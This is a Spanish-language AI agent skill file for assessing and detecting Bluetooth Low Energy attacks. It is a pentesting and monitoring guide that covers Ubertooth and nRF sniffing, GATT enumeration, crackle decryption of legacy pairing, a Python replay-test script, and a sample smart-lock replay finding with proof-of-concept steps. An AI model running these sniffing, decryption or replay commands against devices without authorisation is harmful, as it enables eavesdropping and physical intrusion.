---
name: deteccion-de-ataques-bluetooth-low-energy
description: 'Detecta y analiza ataques de seguridad Bluetooth Low Energy (BLE), incluyendo
  rastreo (sniffing), ataques de repetición (replay), abuso de enumeración GATT e interceptación
  Man-in-the-Middle. Utiliza sniffers Ubertooth One y nRF52840 para captura de paquetes, la
  biblioteca bleak de Python para enumeración de servicios GATT y crackle para descifrado BLE.
  Úsese al evaluar la seguridad BLE de dispositivos IoT, monitorear ataques basados en BLE en
  infraestructura inalámbrica o realizar pruebas de penetración BLE autorizadas. Se activa para
  solicitudes relacionadas con evaluación de seguridad BLE, sniffing con Ubertooth, enumeración
  GATT o detección de ataques de repetición BLE.'
domain: ciberseguridad
subdomain: seguridad-inalambrica
tags:
- ble
- bluetooth
- ubertooth
- nrf-sniffer
- gatt
- seguridad-inalambrica
- seguridad-iot
- ataque-de-repeticion
nist_csf:
- PR.IR-01
- DE.CM-01
- ID.AM-03
mitre_attack:
- T1011.001
- T1557
- T1040
- T1200
---
# Detección de ataques Bluetooth Low Energy

## Descargo de responsabilidad

Esta habilidad está destinada únicamente a pruebas de seguridad autorizadas, ejercicios de pruebas de penetración, competencias CTF y fines educativos. Escuchar, interceptar o manipular comunicaciones Bluetooth sin autorización puede violar leyes federales de escuchas telefónicas y regulaciones locales. Obtenga siempre permiso explícito por escrito antes de realizar cualquier evaluación de seguridad inalámbrica.

## Cuándo usarlo

Utilice esta habilidad cuando:
- Realice evaluaciones de seguridad BLE autorizadas en dispositivos IoT, dispositivos médicos o cerraduras inteligentes
- Monitoree un entorno inalámbrico en busca de ataques de repetición BLE, suplantación o enumeración no autorizada
- Analice capturas de paquetes BLE para detectar ataques Man-in-the-Middle o explotación del emparejamiento
- Enumere servicios y características GATT para identificar permisos de lectura/escritura inseguros en periféricos BLE
- Evalúe la fortaleza del cifrado BLE y pruebe intercambios de emparejamiento descifrables
- Desarrolle capacidades de detección de intrusiones BLE para monitoreo de seguridad inalámbrica

**No usar** para interceptar comunicaciones BLE sin autorización explícita. No despliegue herramientas de escaneo BLE en entornos donde el monitoreo inalámbrico esté prohibido.

## Requisitos previos

- Hardware Ubertooth One para sniffing pasivo de BLE o dongle USB Nordic nRF52840 con firmware nRF Sniffer
- Python 3.10+ con `pip`
- Biblioteca `bleak`: `pip install bleak` (cliente BLE GATT multiplataforma)
- Wireshark con plugins dissectores BLE para análisis de paquetes
- Herramienta `crackle` para análisis de cifrado BLE: compilada desde el código fuente en `github.com/mikeryan/crackle`
- Herramientas CLI `ubertooth-btle`: `apt install ubertooth` (Linux) o compiladas desde el código fuente
- Adaptador Bluetooth 4.0+ en el sistema host para escaneo basado en `bleak`
- Linux recomendado para soporte completo de Ubertooth/nRF sniffer

## Flujo de trabajo

### Paso 1: Descubrimiento del entorno BLE y escaneo de dispositivos

Escanee el entorno para identificar dispositivos BLE y sus datos de anuncio (advertising):

```bash
# Scan for BLE devices using bleak (cross-platform)
python -c "
import asyncio
from bleak import BleakScanner

async def scan():
    devices = await BleakScanner.discover(timeout=10.0)
    for d in devices:
        print(f'{d.address} | RSSI: {d.rssi} | Name: {d.name or \"Unknown\"}')
        for uuid in d.metadata.get('uuids', []):
            print(f'  Service: {uuid}')

asyncio.run(scan())
"

# Passive BLE sniffing with Ubertooth One (promiscuous mode)
ubertooth-btle -p -r capture.pcapng

# Follow a specific BLE connection
ubertooth-btle -f -t AA:BB:CC:DD:EE:FF -r connection.pcapng

# Use nRF Sniffer with Wireshark (via extcap interface)
wireshark -i nRF_Sniffer -k
```

### Paso 2: Enumeración de servicios y características GATT

Conéctese a los periféricos BLE objetivo y enumere su perfil GATT:

```bash
# Enumerate all services, characteristics, and descriptors
python -c "
import asyncio
from bleak import BleakClient

async def enum_gatt(address):
    async with BleakClient(address) as client:
        print(f'Connected: {client.is_connected}')
        for service in client.services:
            print(f'Service: {service.uuid} - {service.description}')
            for char in service.characteristics:
                props = ','.join(char.properties)
                print(f'  Char: {char.uuid} | Props: {props}')
                for desc in char.descriptors:
                    val = await client.read_gatt_descriptor(desc.handle)
                    print(f'    Desc: {desc.uuid} = {val}')

asyncio.run(enum_gatt('AA:BB:CC:DD:EE:FF'))
"
```

Hallazgos relevantes de seguridad durante la enumeración GATT:
- Características con `write-without-response` o `write` sin autenticación
- Características legibles que exponen configuración del dispositivo, credenciales o versiones de firmware
- Falta de protección CCCD (Client Characteristic Configuration Descriptor) en características de notificación

### Paso 3: Captura y análisis de paquetes BLE

Capture el tráfico BLE para análisis fuera de línea:

```bash
# Capture with Ubertooth in PcapNG format (recommended)
ubertooth-btle -f -r capture.pcapng

# Capture in PCAP/PPI format for crackle compatibility
ubertooth-btle -f -c capture_ppi.pcap

# Analyze capture in Wireshark
wireshark capture.pcapng
# Apply display filter: btle
# Filter connection requests: btle.advertising_header.pdu_type == 0x05
# Filter data packets: btle.data_header

# Extract pairing information with tshark
tshark -r capture.pcapng -Y "btle.control_opcode == 0x01" -T fields \
  -e btle.master_bd_addr -e btle.slave_bd_addr
```

### Paso 4: Análisis de cifrado BLE con Crackle

Analice los intercambios de emparejamiento capturados para probar la fortaleza del cifrado:

```bash
# Crack BLE Legacy Pairing (Just Works / passkey)
crackle -i capture_ppi.pcap -o decrypted.pcap

# Crack with known Temporary Key (TK)
crackle -i capture_ppi.pcap -o decrypted.pcap -l 000000

# Analyze decrypted traffic
wireshark decrypted.pcap
```

El emparejamiento heredado BLE (Legacy Pairing) con modo *Just Works* utiliza una TK compuesta solo por ceros, lo que lo hace trivialmente descifrable. La entrada de clave de paso (*passkey*) utiliza un PIN de 6 dígitos (000000-999999) que puede romperse por fuerza bruta en menos de un segundo. Solo BLE Secure Connections (LE Secure Connections con ECDH) ofrece protección adecuada contra escuchas pasivas.

### Paso 5: Detección y pruebas de ataques de repetición (Replay)

Monitoree y pruebe la susceptibilidad a ataques de repetición BLE:

```bash
# Capture characteristic write operations
# Record the raw bytes written to a target characteristic
# Then replay the exact same bytes to test if the device accepts stale commands

python -c "
import asyncio
from bleak import BleakClient

TARGET = 'AA:BB:CC:DD:EE:FF'
CHAR_UUID = '0000fff1-0000-1000-8000-00805f9b34fb'

async def replay_test():
    async with BleakClient(TARGET) as client:
        # Step 1: Read current state
        val = await client.read_gatt_char(CHAR_UUID)
        print(f'Current value: {val.hex()}')

        # Step 2: Write a command (captured from previous session)
        captured_command = bytes.fromhex('0102030405')
        await client.write_gatt_char(CHAR_UUID, captured_command)
        print('Replayed captured command')

        # Step 3: Verify if command was accepted
        new_val = await client.read_gatt_char(CHAR_UUID)
        print(f'New value: {new_val.hex()}')
        if new_val != val:
            print('VULNERABLE: Device accepted replayed command')

asyncio.run(replay_test())
"
```

Indicadores de vulnerabilidad a repetición:
- El dispositivo acepta comandos de escritura capturados previamente sin validación de frescura
- No hay número de secuencia, marca de tiempo ni mecanismo desafío-respuesta en el protocolo
- El estado del dispositivo cambia en respuesta a los comandos retransmitidos

### Paso 6: Detección Man-in-the-Middle

Detecte ataques MITM BLE monitoreando comportamientos anómalos:

```bash
# Monitor for BLE address spoofing (device impersonation)
# Compare advertising data fingerprints over time

# Monitor for unexpected connection parameter changes
tshark -r capture.pcapng -Y "btle.control_opcode == 0x00" -T fields \
  -e btle.control.interval.min -e btle.control.interval.max

# Detect GATTacker/BTLEjuice MITM patterns:
# - Cloned advertising data with different BD_ADDR
# - Rapid connect/disconnect cycles on the same channel
# - Duplicate service UUIDs from different addresses

# Monitor for suspicious pairing requests
tshark -r capture.pcapng -Y "btl2cap.cid == 0x0006" -T fields \
  -e btsmp.opcode -e btsmp.io_capability -e btsmp.auth_req
```

### Paso 7: Monitoreo continuo de seguridad BLE

Despliegue monitoreo continuo BLE para detección de amenazas:

```bash
# Run the agent in monitoring mode
python agent.py --mode monitor --duration 3600 --output ble_alerts.json

# Combine with Ubertooth for passive monitoring
ubertooth-btle -p -r - | python agent.py --mode analyze --pcap-stdin

# Alert on specific threat indicators
python agent.py --mode monitor --alert-on replay,spoofing,weak-pairing
```

## Conceptos clave

| Término | Definición |
|---------|------------|
| **BLE (Bluetooth Low Energy)** | Protocolo inalámbrico de bajo consumo (Bluetooth 4.0+) optimizado para dispositivos IoT, que opera en 2.4 GHz con 40 canales (3 de anuncio y 37 de datos) |
| **GATT (Generic Attribute Profile)** | Modelo de datos BLE que organiza las capacidades del dispositivo en servicios, características y descriptores; interfaz principal para leer/escribir datos BLE |
| **Ubertooth One** | Plataforma de desarrollo inalámbrica de 2.4 GHz de código abierto capaz de sniffing pasivo de BLE y Bluetooth Classic en todos los canales BLE |
| **nRF Sniffer** | Firmware de Nordic Semiconductor para el dongle USB nRF52840 que permite captura de paquetes BLE integrada con Wireshark mediante `extcap` |
| **Ataque de repetición (Replay)** | Ataque en el que comandos BLE capturados previamente se retransmiten a un dispositivo para desencadenar acciones no autorizadas sin conocer las claves de cifrado |
| **Emparejamiento Just Works** | Método de emparejamiento heredado BLE que usa TK=0 sin confirmación del usuario, ofreciendo protección nula contra escuchas pasivas y ataques MITM |
| **LE Secure Connections** | Modo de emparejamiento BLE 4.2+ que utiliza intercambio de claves ECDH (curva P-256) y brinda protección contra escuchas pasivas; recomendado sobre Legacy Pairing |
| **Crackle** | Herramienta de código abierto que explota debilidades en BLE Legacy Pairing para recuperar la clave a largo plazo (LTK) y descifrar el tráfico BLE capturado |
| **GATTacker** | Marco MITM para BLE que clona el perfil GATT y los datos de anuncio de un periférico y retransmite el tráfico entre el dispositivo real y el central víctima |

## Herramientas y sistemas

- **Ubertooth One + ubertooth-btle**: Sniffer de hardware y herramienta CLI para captura pasiva de paquetes BLE en formato pcapng/pcap
- **nRF52840 USB Dongle + nRF Sniffer**: Sniffer BLE de Nordic Semiconductor con integración nativa `extcap` en Wireshark
- **bleak**: Biblioteca cliente BLE GATT multiplataforma con `asyncio` en Python para escaneo, conexión y lectura/escritura de características
- **crackle**: Descifrador de cifrado BLE Legacy Pairing que recupera la LTK de intercambios de emparejamiento capturados
- **Wireshark**: Analizador de protocolos de red con dissectores BLE/BTLE para inspección de paquetes del tráfico capturado
- **GATTacker / BTLEjuice**: Marcos Man-in-the-Middle para BLE destinados a interceptar y modificar tráfico entre central y periférico
- **tshark**: Versión de línea de comandos de Wireshark para extracción y análisis de campos en paquetes BLE mediante scripts

## Errores comunes

- **Limitaciones de salto de canales de Ubertooth**: Ubertooth sigue una conexión a la vez. Si hay múltiples conexiones BLE activas, debe apuntar a una dirección de dispositivo específica con `-t` para seguir sus canales de datos.
- **Publicidad extendida BLE 5.0**: Los dispositivos que usan publicidad extendida BLE 5.0 en canales secundarios pueden no ser capturados por firmware antiguo de Ubertooth. Actualice al último firmware.
- **Diferencias de plataforma en bleak**: El comportamiento del escaneo BLE varía según el sistema operativo. En Linux requiere privilegios root o capacidades apropiadas. En macOS las direcciones de dispositivos son UUIDs aleatorios.
- **crackle requiere Legacy Pairing**: `crackle` solo funciona contra BLE Legacy Pairing (Bluetooth 4.0/4.1). LE Secure Connections (4.2+) utiliza ECDH y no puede descifrarse con este enfoque.
- **Aleatorización de direcciones BLE**: Muchos dispositivos BLE modernos usan direcciones privadas resolubles aleatorias (RPA) que rotan periódicamente, dificultando el seguimiento de dispositivos y conexiones.
- **El formato de captura importa**: Utilice PCAP con encabezados PPI (bandera `-c`) para compatibilidad con `crackle`. PcapNG (bandera `-r`) se recomienda para análisis en Wireshark, pero no es compatible con `crackle`.

## Formato de salida

```
## Finding: BLE Smart Lock Accepts Replayed Unlock Commands

**ID**: BLE-001
**Severity**: Critical (CVSS 9.3)
**Device**: SmartLock-Pro (AA:BB:CC:DD:EE:FF)
**Attack Type**: Replay Attack

**Description**:
The BLE smart lock accepts previously captured GATT write commands
on characteristic 0000fff1-0000-1000-8000-00805f9b34fb without
any freshness validation. An attacker who captures a single unlock
command can replay it indefinitely to unlock the device.

**Proof of Concept**:
1. Capture unlock command: ubertooth-btle -f -t AA:BB:CC:DD:EE:FF -r capture.pcap
2. Extract write payload from characteristic fff1: 01 42 A3 7F 00
3. Replay via bleak: await client.write_gatt_char(CHAR_UUID, bytes.fromhex('0142a37f00'))
4. Lock disengages without re-authentication

**Impact**:
Any attacker within BLE range (~100m with directional antenna) who
captures a single unlock event can replay it to gain physical access
to the protected area indefinitely.

**Remediation**:
Implement challenge-response authentication with per-session nonces.
Each command should include a server-generated challenge that expires
after use. Use LE Secure Connections for pairing to prevent passive
capture of the pairing exchange.
```
